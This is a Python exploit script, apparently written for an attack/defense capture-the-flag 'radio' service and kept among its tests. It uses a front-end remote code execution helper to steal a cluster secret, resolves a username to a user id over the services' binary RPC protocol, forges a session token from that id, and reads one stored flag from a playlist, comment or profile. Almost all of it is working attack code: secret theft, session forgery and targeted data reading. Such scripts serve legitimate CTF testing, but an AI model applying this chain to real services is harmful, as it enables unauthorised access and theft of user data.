#!/usr/bin/env python3
"""v1 targeted flag theft using A/D attack_data (public_flag_id).

The checker PUT returns (public) `public_flag_id` = a minimal locator
  {"vuln":1, "username":"u_...", "playlist_id":N}   # playlist description
  {"vuln":2, "username":"u_...", "playlist_id":N}   # comment
  {"vuln":3, "username":"u_..."}                    # profile about
and (private) `private_content` = the checker state (kept server-side, not
exposed). This runner takes the *public* locator only and reads exactly that
one flag -- no full-database dump.

Chain: Front-RCE -> steal cluster_secret -> LOOKUP uid -> forge v1 session ->
read the single entity the locator points at.

Usage:
  ATTACK_DATA='{"vuln":3,"username":"u_xxxxxxxxxx"}' \
    RADIO_HOST=127.0.0.1 RADIO_PORT=18081 python3 tests/exploits/run_v1_attack_data.py
"""
import os, sys, json, socket, struct, re, subprocess
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import front_inprocess as R

FLAG_RE = re.compile(rb"[A-Z0-9]{31}=")


def _recvn(s, n):
    b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed")
        b += c
    return b


def _rpc(t, sid, op, payload):
    t.sB.sendall(R.rpc_frame(t.secret, sid, op, payload, rid=1))
    hdr = _recvn(t.sB, 56)
    n = struct.unpack("<I", hdr[12:16])[0]
    return _recvn(t.sB, n) if n else b""


def _svc_ip(version, svc):
    names = subprocess.check_output(["docker", "ps", "--format", "{{.Names}}"]).decode().split()
    return R.auth_ip([n for n in names if n.endswith("-v%d-%s-1" % (version, svc))][0])


def main():
    loc = json.loads(os.environ["ATTACK_DATA"])
    host = os.environ.get("RADIO_HOST", "127.0.0.1")
    port = int(os.environ.get("RADIO_PORT", "8080"))

    t = R.Tunnel(host, port)                       # RCE + steal cluster_secret
    user = loc["username"]; vuln = loc["vuln"]; pid = loc.get("playlist_id")

    # username -> uid via AUTH LOOKUP_USERNAME
    t.connect(_svc_ip(1, "auth"), 9001)
    r = _rpc(t, 1, 5, struct.pack("<32s", user.encode()))
    uid = struct.unpack("<Q", r[1:9])[0]
    t.close_target()

    tok = ("%016x" % uid + "0" * 20).encode()      # forged v1 session

    if vuln == 1:
        t.connect(_svc_ip(1, "playlist"), 9003)
        vp = _rpc(t, 3, 3, struct.pack("<QQ36s", uid, pid, tok))
        blob = vp[1 + 8 + 64:1 + 8 + 64 + 512]      # description
    elif vuln == 2:
        t.connect(_svc_ip(1, "comment"), 9004)
        blob = _rpc(t, 4, 2, struct.pack("<QQ36s", uid, pid, tok))   # comments
    else:
        t.connect(_svc_ip(1, "social"), 9002)
        gp = _rpc(t, 2, 7, struct.pack("<QQ36s", uid, uid, tok))
        blob = gp[1:1 + 512]                        # about
    flags = FLAG_RE.findall(blob)
    print("[*] secret:", t.secret.decode())
    print("[*] target:", loc)
    print("[+] flag:", flags[0].decode() if flags else "(not found)")
    assert flags, "flag not found at locator"


if __name__ == "__main__":
    main()
